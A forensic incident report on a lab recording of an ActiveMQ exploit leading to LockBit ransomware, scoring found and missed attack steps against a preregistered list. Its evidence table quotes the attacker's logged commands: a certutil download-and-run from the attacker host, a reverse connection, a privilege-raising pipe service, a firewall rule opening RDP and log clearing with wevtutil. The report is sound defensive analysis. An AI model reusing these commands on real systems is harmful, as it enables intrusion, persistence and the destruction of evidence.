# C1: ActiveMQ exploit to LockBit ransomware

**Known-answer exercise on a public lab recording, not a real incident.** Prepared with an AI assistant, which wrote the queries and this report.

**Result: found 7 of 11** registered items. The questions and items were fixed in [PREREG.md](../PREREG.md) before any query was run. The queries were written after the files had been read offline, as the changelog there says.

All times are UTC, from `TimeCreated`. `6fb7:3221`-style references are the start of the file's `FileId` and the event's `EventIndex`. Passwords, hashes and long encoded text are removed, and addresses are written so they cannot be clicked.

## Summary

An exposed ActiveMQ server was made to download and run a program. That program gave the attacker a remote session, which was raised to SYSTEM. Remote access tools were installed, RDP was opened, event logs were cleared, and 72 minutes after the first malicious event the LockBit program ran on the same computer.

## What happened

The attacker's machine 10.0.2[.]13 connected to the ActiveMQ port on 10.0.2[.]12 (`6fb7:3305`). Ten seconds later the Java process of ActiveMQ started a command that used CertUtil to download a program and run it (`6fb7:3301`). The program connected back to the attacker on port 4444 (`6fb7:3291`).

AnyDesk was installed and set up with a password. Then a short-lived service that only wrote to a named pipe ran (`6fb7:2949`), and after it the same program could start shells as SYSTEM (`6fb7:2907`). A batch file set the RDP port, opened the firewall for it and cleared three event logs. With SYSTEM rights the attacker listed users, tried to query a domain group, installed Radmin, and built LockBit programs from a configuration on the computer itself (`6fb7:2311`).

LB3.exe was started from the desktop session (`6fb7:2250`). It wrote 183 ransom notes in 183 folders. While it ran, the domain Administrator, a different account from the server's own Administrator, logged on over the network from this server to the domain controller (`5555:91`). The logon events do not name the program behind them.

## Timeline

### 2026-04-24

| Time (UTC) | Computer | What the event shows | Event |
|---|---|---|---|
| 09:19:51 | EC2AMAZ-I41BETP | First malicious event: 10.0.2[.]13 connects to the ActiveMQ port 61616 | `6fb7:3305` (record 7133) |
| 09:20:01 | EC2AMAZ-I41BETP | ActiveMQ (Java) starts a command that downloads a program with CertUtil | `6fb7:3301` (record 7134) |
| 09:20:01 | EC2AMAZ-I41BETP | The downloaded program runs | `6fb7:3298` (record 7137) |
| 09:20:03 | EC2AMAZ-I41BETP | It connects to 10.0.2[.]13 on port 4444 | `6fb7:3291` (record 7144) |
| 09:33:22 | EC2AMAZ-I41BETP | AnyDesk is installed, set to start with Windows | `6fb7:3144` (record 7225) |
| 09:35:36 | EC2AMAZ-I41BETP | An AnyDesk password is set (removed here) | `6fb7:3097` (record 7262) |
| 09:49:09 | EC2AMAZ-I41BETP | A service writes to a named pipe as SYSTEM, the pattern of Meterpreter's GetSystem | `6fb7:2949` (record 7338) |
| 09:53:22 | EC2AMAZ-I41BETP | A first shell runs as SYSTEM | `6fb7:2907` (record 7360) |
| 09:54:33 | EC2AMAZ-I41BETP | The downloaded program starts another shell as SYSTEM | `6fb7:2895` (record 7367) |
| 09:56:43 | EC2AMAZ-I41BETP | rdp.bat sets the RDP port to 3389 | `6fb7:2867` (record 7385) |
| 09:56:43 | EC2AMAZ-I41BETP | rdp.bat opens port 3389 in the firewall | `6fb7:2864` (record 7388) |
| 09:56:51 | EC2AMAZ-I41BETP | The Security log is cleared, right after System and Application | `6fb7:2843` (record 7408) |
| 09:56:51 | EC2AMAZ-I41BETP | The Security log records that it was cleared | `5555:977` (record 325374) |
| 10:03:27 | EC2AMAZ-I41BETP | A query for a domain group called "Admins Domain" | `6fb7:2771` (record 7446) |
| 10:11:32 | EC2AMAZ-I41BETP | Radmin Server is installed | `6fb7:2670` (record 7502) |
| 10:30:08 | EC2AMAZ-I41BETP | A LockBit builder makes LB3.exe on this computer | `6fb7:2311` (record 7765) |
| 10:30:53 | EC2AMAZ-I41BETP | RDP connection from 10.0.1[.]10 | `6fb7:2292` (record 7781) |
| 10:31:57 | EC2AMAZ-I41BETP | LB3_pass.exe is started | `6fb7:2259` (record 7807) |
| 10:32:10 | EC2AMAZ-I41BETP | LB3.exe is started, taken here as the start of encryption | `6fb7:2250` (record 7816) |
| 10:32:12 | EC2AMAZ-I41BETP | LB3.exe writes its first ransom note | `6fb7:2241` (record 7825) |
| 10:32:30 | EC2AMAZ-TLJH2O4 | Domain controller: the domain Administrator logs on over the network from 10.0.2[.]12 | `5555:91` (record 329000) |
| 10:32:33 | EC2AMAZ-I41BETP | The ransom note is opened in Notepad | `6fb7:999` (record 9067) |

## Scored items

| Item | What the evidence must show | ATT&CK | Result | Evidence, or why not |
|---|---|---|---|---|
| L1 | The ActiveMQ (Java) process starts a command that downloads a file with CertUtil | T1190, T1105 | **Found** | The parent process is java.exe, the working folder is ActiveMQ's, and the command calls certutil with a link on the attacker's machine. `6fb7:3301` (record 7134). |
| L2 | The downloaded program runs | T1059.003 | **Found** | The file saved by CertUtil starts and connects out. `6fb7:3298` (record 7137). `6fb7:3291` (record 7144). |
| L3 | Privileges raised to SYSTEM through a short-lived service (Meterpreter GetSystem) | T1134.001 | **Found** | A service with a random name writes to a pipe of the same name as SYSTEM, and is disabled again within the same second. After it, the program could start shells as SYSTEM. `6fb7:2950` (record 7337). `6fb7:2949` (record 7338). `6fb7:2948` (record 7339). `6fb7:2907` (record 7360). `6fb7:2895` (record 7367). |
| L4 | LSASS memory opened by a process that has no reason to read it | T1003.001 | **Not found** | No process access event (Sysmon 10) and no handle event on LSASS (Security 4656 or 4663) exists in the files, so this could not be seen even if it happened. |
| L5 | Domain administrators group queried | T1069.002 | **Not found** | The only group queries name "Admins Domain", which is not the Domain Admins group. It was probably meant, but "probably" does not count. See the query `L5-near`. |
| L6 | A service with an encoded PowerShell command created on another host | T1021.002, T1569.002 | **Not found** | No service with a PowerShell command was created or started on any computer in the files. |
| L7 | RDP allowed through the firewall or its port set by command line | T1562.004, T1021.001 | **Found** | Both parts are there: the port is set and the firewall rule is added. `6fb7:2867` (record 7385). `6fb7:2864` (record 7388). |
| L8 | AnyDesk installed | T1219 | **Found** | The installer runs, and AnyDesk then runs as a service. `6fb7:3144` (record 7225). `6fb7:3133` (record 7236). |
| L9 | Windows event logs cleared | T1070.001 | **Found** | Three wevtutil commands, and the Security log's own event 1102. `6fb7:2843` (record 7408). `6fb7:2844` (record 7407). `6fb7:2845` (record 7406). `5555:977` (record 325374). |
| L10 | Defender settings changed with SystemSettingsAdminFlows.exe | T1562.001 | **Not found** | The program name does not occur in any field of the three files. |
| L11 | The LockBit program runs or its effect on files is visible | T1486 | **Found** | LB3.exe runs, writes 183 ransom notes, and one is opened. File contents are not logged, so the encryption itself is not visible, only the program and its notes. `6fb7:2250` (record 7816). `6fb7:2241` (record 7825). `6fb7:999` (record 9067). |

## Evidence

Queries are in [`queries/cases/C1`](../queries/cases/C1), their saved output in [`evidence/cases/C1.json`](../evidence/cases/C1.json). They ran on 2026-12-24 16:10 UTC. The key events, as the queries returned them:

| Event | Shows |
|---|---|
| `6fb7:3301` | `C:\Program Files\Java\jdk-26.0.1\bin\java.exe started: cmd.exe /c "certutil -urlcache -f hxxp://10.0.2[.]13:8080/2aXLOl2E_xIIBzjdZCjVVQ %%TEMP%%\qSwUwejx.exe & start /B %%TEMP%%\qSwUwejx.exe" (folder: C:\Users\Administrator\Downloads\apache-activemq-5.18.1-bin\apache-activemq-5.18.1\)` |
| `6fb7:3298` | `C:\Windows\System32\cmd.exe started as EC2AMAZ-I41BETP\Administrator: C:\Users\ADMINI~1\AppData\Local\Temp\2\qSwUwejx.exe` |
| `6fb7:3291` | `C:\Users\ADMINI~1\AppData\Local\Temp\2\qSwUwejx.exe -> 10.0.2[.]13:4444` |
| `6fb7:2950` | `HKLM\System\CurrentControlSet\Services\kwayzc\ImagePath = cmd.exe /c echo kwayzc > \\.\pipe\kwayzc` |
| `6fb7:2949` | `C:\Windows\System32\services.exe started as NT AUTHORITY\SYSTEM: cmd.exe /c echo kwayzc > \\.\pipe\kwayzc` |
| `6fb7:2948` | `HKLM\System\CurrentControlSet\Services\kwayzc\Start = DWORD (0x00000004)` |
| `6fb7:2907` | `- started as NT AUTHORITY\SYSTEM: C:\Windows\system32\cmd.exe ege` |
| `6fb7:2895` | `C:\Users\ADMINI~1\AppData\Local\Temp\2\qSwUwejx.exe started as NT AUTHORITY\SYSTEM: C:\Windows\system32\cmd.exe s` |
| `6fb7:2867` | `C:\Windows\System32\cmd.exe started: reg add "hklm\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v "PortNumber" /t REG_DWORD /d 3389 /f` |
| `6fb7:2864` | `C:\Windows\System32\cmd.exe started: netsh advfirewall firewall add rule name="RDP Port 3389" profile=any protocol=TCP action=allow dir=in localport=3389` |
| `6fb7:3144` | `C:\Windows\System32\cmd.exe started as EC2AMAZ-I41BETP\Administrator: anydesk.exe --install "C:\Program Files (x86)\AnyDesk" --start-with-win --silent` |
| `6fb7:3133` | `C:\Windows\System32\services.exe started as NT AUTHORITY\SYSTEM: "C:\Program Files (x86)\AnyDesk\AnyDesk.exe" --service` |
| `6fb7:2843` | `wevtutil cl Security (from: cmd.exe /c rdp.bat)` |
| `6fb7:2844` | `wevtutil cl Application (from: cmd.exe /c rdp.bat)` |
| `6fb7:2845` | `wevtutil cl System (from: cmd.exe /c rdp.bat)` |
| `5555:977` | `Security log cleared by EC2AMAZ-I41BETP\Administrator` |
| `6fb7:2250` | `C:\Windows\explorer.exe started as EC2AMAZ-I41BETP\Administrator: "C:\Intel\Build\LB3.exe"` |
| `6fb7:2241` | `C:\Intel\Build\LB3.exe wrote C:\Users\Administrator\Downloads\7duXYi3SC.README.txt` |
| `6fb7:999` | `C:\Windows\explorer.exe started as EC2AMAZ-I41BETP\Administrator: "C:\Windows\system32\NOTEPAD.EXE" C:\Users\Administrator\Desktop\7duXYi3SC.README.txt` |

## Answers to the registered questions

1. **How did the attacker get code to run on the first server, and which process shows it?** Through the ActiveMQ port: java.exe started cmd.exe, which ran certutil and then the downloaded program (`6fb7:3301`). The connection to port 61616 just before it is the likely trigger, but the request itself is not logged.
2. **How did they get higher privileges and credentials?** SYSTEM came from a service writing to a named pipe (`6fb7:2949`). How credentials were taken, if at all, is not visible: there is no evidence of LSASS being read.
3. **Which other computers were reached, and how?** The domain controller EC2AMAZ-TLJH2O4 was reached over the network. After failed Kerberos sign-ins (`5555:110`), the domain Administrator logged on there from the ActiveMQ server with NTLM (`5555:91`), in the same minute as LB3.exe ran. The events do not name the program that did it, and the attacker's tools and address do not appear on any other computer (query `other-hosts`).
4. **What was changed to keep access or to hide?** AnyDesk with a password, Radmin, and RDP opened in the firewall keep access. Clearing the event logs hides it.
5. **When did encryption start, and how long was that after the first malicious event in the recording?** LB3.exe started at 10:32:10, 72 minutes after the first malicious event at 09:19:51.

## Impact

In the lab, one server was fully controlled and had ransomware run on it as Administrator. LB3.exe also made 2,030 registry changes to event log channels, which can stop later logging. A logon of the domain Administrator from this server to the domain controller succeeded (`5555:91`), so the domain has to be treated as reached. The files cannot show how many documents were encrypted or whether data was taken.

## Response steps

What a responder would do if this were a live case:

1. Disconnect the server from the network but keep it running, so that memory can be collected.
2. Block the attacker's address 10.0.2[.]13 and look for connections to it from every other computer.
3. Check the domain controller for changes from the time of the network logons. Reset the passwords of the domain Administrator, of the server's own Administrator and of every account that was used on the server. Treat stored credentials as stolen.
4. Look on all computers for AnyDesk and Radmin installs, for the RDP firewall rule, and for the hash of the downloaded program.
5. Rebuild the server from a clean image, update ActiveMQ and take port 61616 off untrusted networks. Restore data from backups made before the first malicious event.

## Lessons

- Java starting cmd.exe or certutil on a server is rare in normal work and was visible at the very start.
- Clearing the logs did not hide the attack, because this recording still holds the events from before it.
- Sysmon did not record process access here. Without it, or handle auditing, credential theft from LSASS stays invisible.
- Files in this recording also contain the lab's own set-up from earlier the same day, which has to be separated from the attack.

## Also seen, not scored

- The AnyDesk password was set on the command line, so it is readable in the log (`6fb7:3097`).
- Discovery commands such as net user and net view as SYSTEM (`6fb7:2778`; `6fb7:2763`) (T1087, T1018).
- Radmin Server was installed as a second remote access tool (`6fb7:2670`) (T1219).
- A file was saved under the name of Advanced IP Scanner (`6fb7:2739`) (T1105). The link was a web page, so it is probably not the program, and no event shows it running.
- The LockBit builder ran on the victim itself, making several variants (`6fb7:2311`) (T1587.001). That is unusual for a real attack and probably a shortcut of the lab.
- An RDP connection came from 10.0.1[.]10 shortly before LB3.exe was started (`6fb7:2292`) (T1021.001). It may belong to the lab's operator.
- The Security log was cleared a second time, seconds after LB3.exe started (`5555:75`).

## Data

| FileId | File | Events | First | Last | Odd dates | BITS client events |
|---|---|---|---|---|---|---|
| `405c2a15b183abd9` | windows-powershell.log | 43,105 | 2026-04-24T06:09:08 | 2026-04-24T10:32:13 | 0 | 0 |
| `55555312391cf49c` | windows-security.log | 16,946 | 2026-04-24T01:03:00 | 2026-04-24T10:36:59 | 0 | 0 |
| `6fb7acc46cae3150` | windows-sysmon.log | 13,462 | 2026-04-24T06:29:08 | 2026-04-24T10:34:55 | 0 | 0 |

Odd dates are events more than 30 days from the middle of their file. By the registered rule they would be left out of the timeline and evidence.

## Documentation used

- dataset: https://github.com/splunk/attack_data/tree/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/apt_simulations/ActiveMQ_exploit_Lockbit_Ransomware
- report: https://thedfirreport.com/2026/02/23/apache-activemq-exploit-leads-to-lockbit-ransomware/

Known limits from the plan: The dataset says it is based on the report. It does not say which steps were repeated, and all events are from one day while the report covers 19. Steps that were left out will count as not found. There is no System log, so L3 and L8 depend on other logs.

This page is generated by `scripts/cases.py report`.
